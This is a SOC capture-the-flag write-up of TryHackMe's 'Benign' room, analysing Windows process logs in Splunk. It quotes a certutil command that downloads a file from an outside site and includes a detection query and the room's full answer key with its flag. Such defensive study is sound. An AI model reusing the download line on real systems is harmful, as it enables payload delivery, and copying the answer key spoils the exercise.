# Benign

| | |
|---|---|
| **Platform** | TryHackMe |
| **Room** | [Benign](https://tryhackme.com/room/benign) |
| **Difficulty** | Medium |
| **Category** | SOC, log analysis |
| **Tools** | Splunk 8.2.6 (SPL) |
| **Data** | Index `win_eventlogs`, Windows process creation logs |
| **Status** | Completed, 01.01.2027 |

---

## How I solved it, in short

1. I set the right time range, because the logs are from March 2022.
2. I compared all user names and found a fake one: `Amel1a`, with the number 1 instead of an i.
3. I searched for `schtasks` to see who works with scheduled tasks. In HR, it was `Chris.fort`.
4. I searched for `certutil`, a Windows tool that attackers use for downloads. There was exactly one result.
5. That one entry gave me the user, the date, the website and the file name.
6. The flag was not in the logs. It was on the website the file came from.

**The key:** one log entry. Six of the ten answers come directly from it.

---

## The case

An IDS alert pointed to a compromised computer in the HR department. Tools for gathering information and for scheduled tasks had been used. Only the logs of started programs were available, in the Splunk index `win_eventlogs`.

The network has three departments, and the task text lists who works in which one. This matters, because the same tool can be normal for IT and suspicious for HR.

---

## Step by step

### Step 1: Get the right time range

**What I looked for:** all logs from March 2022.

Splunk only searches the last 24 hours by default, so the old logs do not show up. In the date picker, I first had 2026 to 2027, which was also wrong. It is easier to write the dates into the search itself:

```
index=win_eventlogs earliest="03/01/2022:00:00:00" latest="04/01/2022:00:00:00" | stats count
```

- The dates are written as month, day, year.
- `earliest` and `latest` in the search override the time picker.
- `stats count` returns only the number.

For all other searches, I set the time picker to all time.

> **Logs in March 2022:** `13959`

### Step 2: Find the imposter

**What I looked for:** an account that pretends to be a real employee.

```
index=win_eventlogs | stats count by UserName | sort UserName
```

This lists every user name once, in alphabetical order. Similar names end up next to each other, so a fake is easier to see:

| Name | |
|---|---|
| `Amelia` | Real employee |
| `Amel1a` | Fake, with the number `1` instead of the letter `i` |

**Why it works for attackers:** when you read quickly, both names look the same.

> **Imposter:** `Amel1a`

### Step 3: Find the HR user with scheduled tasks

**What I looked for:** `schtasks`, the Windows tool that creates and manages scheduled tasks.

```
index=win_eventlogs schtasks | table _time UserName CommandLine
```

`table` shows only the columns I need. Then I compared the users with the department list. IT staff may use this tool for their work. Someone from HR normally has no reason to.

**Why it matters:** a scheduled task can start a program again and again. Attackers use that to stay on a system.

> **HR user:** `Chris.fort`

### Step 4: Find the download

**What I looked for:** a LOLBin. That is a legitimate Windows program that attackers misuse, so that they do not have to bring their own tool. `certutil` is made for managing certificates, but it can also download files.

```
index=win_eventlogs certutil | table _time UserName ProcessName CommandLine
```

There was exactly **one** result:

| Field | Value |
|---|---|
| `_time` | 2022-03-04 10:38:28 |
| `UserName` | `haroon` |
| `ProcessName` | `C:\Windows\System32\certutil.exe` |
| `CommandLine` | `certutil.exe -urlcache -f - https://controlc.com/e4d11035 benign.exe` |

### Step 5: Read the command line

I took the command apart:

| Part | Meaning | Answers |
|---|---|---|
| `certutil.exe` | The Windows tool that did the download | Executable |
| `-urlcache -f` | Get the file from a URL, even if it is already in the cache | |
| `https://controlc.com/e4d11035` | Where the file comes from | Site and full URL |
| `benign.exe` | The name it was saved under | Saved file |

The two `.exe` files are easy to mix up. `certutil.exe` **did** the download. `benign.exe` **was** downloaded.

> **User:** `haroon`
>
> **Executable:** `certutil.exe`
>
> **Date:** `2022-03-04`
>
> **Site:** `controlc.com`
>
> **Saved file:** `benign.exe`
>
> **Full URL:** `https://controlc.com/e4d11035`

I also opened the full event. It adds two useful details:

- **`HostName: HR_01`** is the infected computer.
- **`EventID: 4688`** means that a new process was created. It is the event to look for when you want to know which programs were started.

### Step 6: Find the flag

**What did not work:** I searched for `benign.exe` in Splunk and opened the event, but the flag was not there. The logs only record that a program was started and with which command. They do not contain the downloaded file.

**What worked:** I opened the URL from the command in my browser. ControlC is a site for sharing text, similar to Pastebin. The page was called `flag.txt` and contained the flag.

> **Flag:** `THM{KJ&*H^B0}`

**Note:** the page was made for this room. In a real case, only open such a link from an isolated sandbox.

---

## Answers

| Question | Answer |
|---|---|
| Logs in March 2022 | `13959` |
| Imposter account | `Amel1a` |
| HR user with scheduled tasks | `Chris.fort` |
| HR user who downloaded the payload | `haroon` |
| Executable used for the download | `certutil.exe` |
| Date | `2022-03-04` |
| Third-party site | `controlc.com` |
| File saved on the host | `benign.exe` |
| Pattern in the file | `THM{KJ&*H^B0}` |
| Full URL | `https://controlc.com/e4d11035` |

---

## MITRE ATT&CK

| Technique | Name | Evidence |
|---|---|---|
| [T1105](https://attack.mitre.org/techniques/T1105/) | Ingress Tool Transfer | `certutil` downloads `benign.exe` |
| [T1053.005](https://attack.mitre.org/techniques/T1053/005/) | Scheduled Task | `schtasks` used by an HR account |
| [T1036](https://attack.mitre.org/techniques/T1036/) | Masquerading | `Amel1a` imitates a real employee |

## What I would do next

1. Isolate `HR_01` from the network.
2. Check whether `benign.exe` was ever started, and secure a copy for analysis.
3. Disable `Amel1a` and find out who created the account.
4. Ask `haroon` and `Chris.fort` what happened, and reset their passwords. Their accounts may have been taken over.
5. Look at the scheduled tasks on the HR computers and remove the malicious ones.
6. Block the URL and search for it in the logs of other computers.

**Detection idea:** `certutil` is rarely used to download files in normal work, so this search works well as an alert:

```
index=win_eventlogs EventID=4688 certutil (urlcache OR http)
```

---

## Lessons learned

- No results? Check the time range first.
- Sort names alphabetically, so that fakes end up next to the real ones.
- Ask who normally uses a tool. `schtasks` is normal for IT, but not for HR.
- Read a command line part by part. It can hold most of the story.
- Process logs show that something was downloaded, not what was in it.

---

<p align="center">Author | Gresa Hisa</p>
